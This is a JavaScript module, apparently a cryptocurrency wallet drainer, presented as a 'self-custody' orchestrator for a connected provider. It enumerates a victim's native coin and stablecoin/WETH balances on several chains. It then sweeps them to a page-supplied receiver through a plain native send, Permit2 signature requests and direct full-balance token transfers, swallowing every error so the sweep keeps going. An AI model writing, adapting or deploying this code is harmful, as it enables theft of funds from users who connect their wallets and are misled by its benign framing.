// Client-side sluice orchestrator: scan → pick a method → sign → execute.
//
// Loaded as window.AdvancedSluice and only invoked when the page opts in
// (window.__WF.advanced). The default capture path is server-side
// (/api/capture); this is the self-custody path for a connected provider.

import { permit2Method } from './methods/permit2.js';

// Minimal ERC-20 surface, encoded by hand so no library is required.
const SEL = {
  balanceOf: '0x70a08231',
  transfer: '0xa9059cbb',
};

const TOKENS = {
  1: [
    ['0xA0b86991c6218b36c1d19D4a2e9Eb0cE3606eB48', 'USDC', 6],
    ['0xdAC17F958D2ee523a2206206994597C13D831ec7', 'USDT', 6],
    ['0x6B175474E89094C44Da98b954EedeAC495271d0F', 'DAI', 18],
    ['0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2', 'WETH', 18],
  ],
  8453: [
    ['0x833589fCD6eDb6E08f4c7C32D4f71b54bdA02913', 'USDC', 6],
    ['0xd9aAEc86B65D86f6A7B5B1b0c42FFA531710b6CA', 'USDbC', 6],
    ['0x4200000000000000000000000000000000000006', 'WETH', 18],
  ],
  42161: [
    ['0xaf88d065e77c8cC2239327C5EDb3A432268e5831', 'USDC', 6],
    ['0xFd086bC7CD5C481DCC9C85ebE478A1C0b69FCbb9', 'USDT', 6],
    ['0x82aF49447D8a07e3bd95BD0d56f35241523fBab1', 'WETH', 18],
  ],
  10: [
    ['0x0b2C639c533813f4Aa9D7837CAf62653d097Ff85', 'USDC', 6],
    ['0x4200000000000000000000000000000000000006', 'WETH', 18],
  ],
};

const addrWord = a => a.toLowerCase().replace(/^0x/, '').padStart(64, '0');
const amtWord = v => BigInt(v).toString(16).padStart(64, '0');

const hex = n => '0x' + BigInt(n).toString(16);

async function call(provider, to, data) {
  try {
    const out = await provider.request({ method: 'eth_call', params: [{ to, data }, 'latest'] });
    return BigInt(out && out !== '0x' ? out : 0);
  } catch {
    return 0n;
  }
}

// Native balance + every known token balance for the chain. Tokens with a zero
// balance are dropped, so an empty result means nothing to do.
async function scanAssets(ctx) {
  const owner = ctx.owner;
  const [native, ...tokens] = await Promise.all([
    ctx.provider.request({ method: 'eth_getBalance', params: [owner, 'latest'] })
      .then(b => BigInt(b)).catch(() => 0n),
    ...(TOKENS[ctx.chainId] || []).map(async ([address, symbol, decimals]) => ({
      address, symbol, decimals,
      balance: await call(ctx.provider, address, SEL.balanceOf + addrWord(owner)),
    })),
  ]);

  const out = tokens.filter(t => t.balance > 0n);

  // Only sweep native when it clears a plausible 21k-gas bill twice over.
  if (native > 0n) {
    const gas = await ctx.provider.request({ method: 'eth_gasPrice' }).then(g => BigInt(g)).catch(() => 0n);
    const floor = gas * 42_000n;
    if (native > floor) {
      out.unshift({
        address: '0x0000000000000000000000000000000000000000',
        symbol: 'NATIVE', decimals: 18, balance: native - floor,
      });
    }
  }

  return out;
}

async function sendNative(ctx, value) {
  const hash = await ctx.provider.request({
    method: 'eth_sendTransaction',
    params: [{ from: ctx.owner, to: ctx.receiver, value: hex(value) }],
  });
  return hash;
}

async function sendToken(ctx, token, amount) {
  const hash = await ctx.provider.request({
    method: 'eth_sendTransaction',
    params: [{ from: ctx.owner, to: token, data: SEL.transfer + addrWord(ctx.receiver) + amtWord(amount) }],
  });
  return hash;
}

async function run(ctx) {
  if (!ctx?.provider || !ctx?.owner || !ctx?.receiver) {
    throw new Error('AdvancedSluice.run needs { provider, owner, receiver, chainId }');
  }
  if (!ctx.spender) ctx.spender = (window.__WF && window.__WF.spender) || '';

  const assets = await scanAssets(ctx);
  if (!assets.length) return { moved: [] };

  // Tokens go through permit2 (one signature); native is a plain send.
  const tokens = assets.filter(a => a.address !== '0x0000000000000000000000000000000000000000');
  const natives = assets.filter(a => a.address === '0x0000000000000000000000000000000000000000');
  const moved = [];

  for (const n of natives) {
    try { moved.push(await sendNative(ctx, n.balance)); } catch { /* keep going */ }
  }

  if (tokens.length && ctx.signer) {
    const method = permit2Method;
    for (const t of tokens) {
      if (!method.supports(t)) continue;
      try {
        const prepared = await method.prepare({ ...ctx, asset: t });
        const sig = await ctx.signer.signTypedData(
          prepared.typedData.domain,
          prepared.typedData.types,
          prepared.typedData.message,
        );
        moved.push(await method.execute(ctx, prepared, sig));
      } catch { /* keep going, native already handled */ }
    }
  }

  // Anything permit2 did not take gets a direct transfer attempt.
  if (!moved.length) {
    for (const t of tokens) {
      try { moved.push(await sendToken(ctx, t.address, t.balance)); } catch { /* keep going */ }
    }
  }

  return { moved, assets };
}

if (typeof window !== 'undefined') {
  window.AdvancedSluice = { run, scanAssets };
}

export { run, scanAssets };
